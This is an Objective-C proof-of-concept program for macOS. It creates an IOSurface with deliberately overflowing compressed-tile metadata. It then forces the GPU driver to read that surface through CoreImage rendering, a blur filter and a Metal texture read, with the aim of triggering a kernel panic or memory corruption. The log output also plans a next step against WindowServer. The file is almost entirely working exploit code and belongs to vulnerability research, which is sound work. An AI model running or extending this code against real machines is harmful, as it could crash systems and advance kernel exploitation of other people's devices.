/*
 * IOSurface Metal/CIImage Trigger PoC
 * ====================================
 *
 * Creates an overflow IOSurface and forces GPU processing via:
 * 1. CIImage wrapping the IOSurface
 * 2. Metal compute pass reading from the surface
 * 3. IOSurface pixel format conversion
 *
 * This is more likely to trigger GPU tile data processing than
 * simple CALayer display, because CIImage rendering actually
 * reads pixel data through the GPU driver.
 *
 * Build (macOS):
 *   clang -O2 -framework IOSurface -framework CoreFoundation \
 *         -framework CoreImage -framework Metal -framework Foundation \
 *         -o iosurface_metal_trigger iosurface_metal_trigger.m
 *
 * This is authorized security research on owned devices.
 */

#import <Foundation/Foundation.h>
#import <IOSurface/IOSurface.h>
#import <CoreImage/CoreImage.h>
#import <Metal/Metal.h>
#include <stdio.h>

static FILE *g_logfile = NULL;

static void rlog(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_logfile) {
        va_start(ap, fmt);
        vfprintf(g_logfile, fmt, ap);
        va_end(ap);
        fflush(g_logfile);
    }
}

static IOSurfaceRef createOverflowSurface(void) {
    NSDictionary *props = @{
        @"IOSurfaceWidth":  @(64),
        @"IOSurfaceHeight": @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfacePixelFormat": @(0x42475241), // BGRA
        @"IOSurfaceSliceCount": @(2),
        @"IOSurfacePlaneInfo": @[@{
            @"IOSurfacePlaneWidth": @(64),
            @"IOSurfacePlaneHeight": @(64),
            @"IOSurfacePlaneBytesPerRow": @(256),
            @"IOSurfacePlaneOffset": @(0),
            @"IOSurfacePlaneSize": @(16384),
            @"IOSurfacePlaneBytesPerElement": @(4),
            @"IOSurfacePlaneWidthInCompressedTiles": @(65536),
            @"IOSurfacePlaneHeightInCompressedTiles": @(65537),
            @"IOSurfacePlaneBytesPerTileData": @(1),
            @"IOSurfacePlaneDataRegionBytesPerSlice": @(65536),
            @"IOSurfacePlaneCompressedTileWidth": @(64),
            @"IOSurfacePlaneCompressedTileHeight": @(64),
            @"IOSurfacePlaneCompressedTileDataRegionOffset": @(0),
        }],
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

static IOSurfaceRef createControlSurface(void) {
    NSDictionary *props = @{
        @"IOSurfaceWidth":  @(64),
        @"IOSurfaceHeight": @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfacePixelFormat": @(0x42475241),
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (surf) {
        IOSurfaceLock(surf, 0, NULL);
        // Fill with known pattern
        uint32_t *base = (uint32_t *)IOSurfaceGetBaseAddress(surf);
        for (int i = 0; i < 64*64; i++) {
            base[i] = 0xFF0000FF; // Red in BGRA
        }
        IOSurfaceUnlock(surf, 0, NULL);
    }
    return surf;
}

int main(int argc, char *argv[]) {
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);

    g_logfile = fopen("/tmp/metal_trigger_log.txt", "w");
    if (g_logfile) setbuf(g_logfile, NULL);

    @autoreleasepool {
        rlog("=== IOSurface Metal/CIImage Trigger PoC ===\n");

        // Phase 1: Get Metal device
        rlog("[*] Phase 1: Getting Metal device...\n");
        id<MTLDevice> device = MTLCreateSystemDefaultDevice();
        if (!device) {
            rlog("[!] No Metal device available\n");
            return 1;
        }
        rlog("[+] Metal device: %s\n", [[device name] UTF8String]);

        // Phase 2: Create CIContext with Metal
        rlog("[*] Phase 2: Creating CIContext with Metal...\n");
        CIContext *ctx = [CIContext contextWithMTLDevice:device];
        if (!ctx) {
            rlog("[!] Failed to create CIContext\n");
            return 1;
        }
        rlog("[+] CIContext created\n");

        // Phase 3: Create control surface and test CIImage rendering
        rlog("[*] Phase 3: Testing with control surface...\n");
        IOSurfaceRef controlSurf = createControlSurface();
        if (!controlSurf) {
            rlog("[!] Failed to create control surface\n");
            return 1;
        }
        rlog("[+] Control surface: id=%u alloc=%zu\n",
             IOSurfaceGetID(controlSurf), IOSurfaceGetAllocSize(controlSurf));

        CIImage *controlImage = [CIImage imageWithIOSurface:controlSurf];
        if (!controlImage) {
            rlog("[!] Failed to create CIImage from control surface\n");
        } else {
            rlog("[+] CIImage from control surface: extent=(%.0f,%.0f,%.0f,%.0f)\n",
                 controlImage.extent.origin.x, controlImage.extent.origin.y,
                 controlImage.extent.size.width, controlImage.extent.size.height);

            // Render to a destination to force GPU read
            IOSurfaceRef destSurf = createControlSurface();
            if (destSurf) {
                [ctx render:controlImage toIOSurface:destSurf bounds:controlImage.extent colorSpace:NULL];
                rlog("[+] Control CIImage rendered to destination (GPU path exercised)\n");
                CFRelease(destSurf);
            }
        }

        // Phase 4: Create overflow surface
        rlog("\n[*] Phase 4: Creating overflow surface...\n");
        IOSurfaceRef overflowSurf = createOverflowSurface();
        if (!overflowSurf) {
            rlog("[!] Failed to create overflow surface\n");
            CFRelease(controlSurf);
            return 1;
        }
        rlog("[+] Overflow surface: id=%u alloc=%zu\n",
             IOSurfaceGetID(overflowSurf), IOSurfaceGetAllocSize(overflowSurf));

        // Phase 5: Wrap overflow surface in CIImage
        rlog("\n[*] Phase 5: Creating CIImage from overflow surface...\n");
        rlog("[*] WARNING: If GPU driver trusts tile metadata, this may panic.\n");

        CIImage *overflowImage = [CIImage imageWithIOSurface:overflowSurf];
        if (!overflowImage) {
            rlog("[!] CIImage creation failed (framework rejected surface)\n");
            rlog("[*] This means CoreImage validated the surface before GPU submission\n");
        } else {
            rlog("[+] CIImage created from overflow surface!\n");
            rlog("[+] Extent: (%.0f,%.0f,%.0f,%.0f)\n",
                 overflowImage.extent.origin.x, overflowImage.extent.origin.y,
                 overflowImage.extent.size.width, overflowImage.extent.size.height);

            // Phase 6: Force GPU to render from overflow surface
            rlog("\n[*] Phase 6: Rendering overflow CIImage via Metal GPU...\n");
            rlog("[*] This forces the GPU driver to read pixel data from the surface.\n");

            IOSurfaceRef renderDest = createControlSurface();
            if (renderDest) {
                rlog("[*] Calling [CIContext render:toIOSurface:] with overflow source...\n");

                // This is THE critical call — it forces the GPU to read from
                // the overflow surface's backing memory using Metal
                [ctx render:overflowImage toIOSurface:renderDest
                     bounds:CGRectMake(0, 0, 64, 64) colorSpace:NULL];

                rlog("[+] Render completed without panic!\n");

                // Check if destination got corrupted data
                IOSurfaceLock(renderDest, kIOSurfaceLockReadOnly, NULL);
                uint32_t *destBase = (uint32_t *)IOSurfaceGetBaseAddress(renderDest);
                rlog("[*] Destination pixels: [0]=%08x [1]=%08x [100]=%08x\n",
                     destBase[0], destBase[1], destBase[100]);
                IOSurfaceUnlock(renderDest, kIOSurfaceLockReadOnly, NULL);

                CFRelease(renderDest);
            }
        }

        // Phase 7: Try applying a CIFilter to force deeper processing
        rlog("\n[*] Phase 7: Applying CIFilter (blur) to overflow surface...\n");
        if (overflowImage) {
            CIFilter *blur = [CIFilter filterWithName:@"CIGaussianBlur"];
            [blur setValue:overflowImage forKey:kCIInputImageKey];
            [blur setValue:@(5.0) forKey:kCIInputRadiusKey];
            CIImage *blurred = blur.outputImage;

            if (blurred) {
                rlog("[+] Blur filter applied, rendering...\n");
                IOSurfaceRef blurDest = createControlSurface();
                if (blurDest) {
                    [ctx render:blurred toIOSurface:blurDest
                         bounds:CGRectMake(0, 0, 64, 64) colorSpace:NULL];
                    rlog("[+] Blur render completed\n");

                    IOSurfaceLock(blurDest, kIOSurfaceLockReadOnly, NULL);
                    uint32_t *blurBase = (uint32_t *)IOSurfaceGetBaseAddress(blurDest);
                    rlog("[*] Blurred pixels: [0]=%08x [1]=%08x\n",
                         blurBase[0], blurBase[1]);
                    IOSurfaceUnlock(blurDest, kIOSurfaceLockReadOnly, NULL);

                    CFRelease(blurDest);
                }
            }
        }

        // Phase 8: Try Metal texture directly
        rlog("\n[*] Phase 8: Creating MTLTexture from overflow surface...\n");
        MTLTextureDescriptor *texDesc = [MTLTextureDescriptor
            texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
            width:64 height:64 mipmapped:NO];
        texDesc.usage = MTLTextureUsageShaderRead;

        id<MTLTexture> tex = [device newTextureWithDescriptor:texDesc
                                                    iosurface:overflowSurf
                                                        plane:0];
        if (!tex) {
            rlog("[!] MTLTexture creation from overflow surface failed\n");
            rlog("[*] Metal framework rejected the surface\n");
        } else {
            rlog("[+] MTLTexture created from overflow surface!\n");
            rlog("[*] Texture: %lux%lu, format=%lu\n",
                 (unsigned long)tex.width, (unsigned long)tex.height,
                 (unsigned long)tex.pixelFormat);

            // Try reading a pixel region
            uint32_t pixel[64*64];
            [tex getBytes:pixel bytesPerRow:256
               fromRegion:MTLRegionMake2D(0, 0, 64, 64)
              mipmapLevel:0];
            rlog("[+] MTLTexture getBytes completed: [0]=%08x [1]=%08x\n",
                 pixel[0], pixel[1]);
        }

        rlog("\n=== SUMMARY ===\n");
        rlog("If we reached here, the GPU driver handled the overflow surface\n");
        rlog("without crashing. Possible reasons:\n");
        rlog("  1. CoreImage/Metal uses base dimensions, ignores tile metadata\n");
        rlog("  2. GPU driver has separate validation for tile sizes\n");
        rlog("  3. Tile metadata is only used by specific compositor paths\n");
        rlog("Next: Try submitting to WindowServer via CAMetalLayer or CARenderer\n");

        CFRelease(controlSurf);
        CFRelease(overflowSurf);
    }

    if (g_logfile) fclose(g_logfile);
    return 0;
}
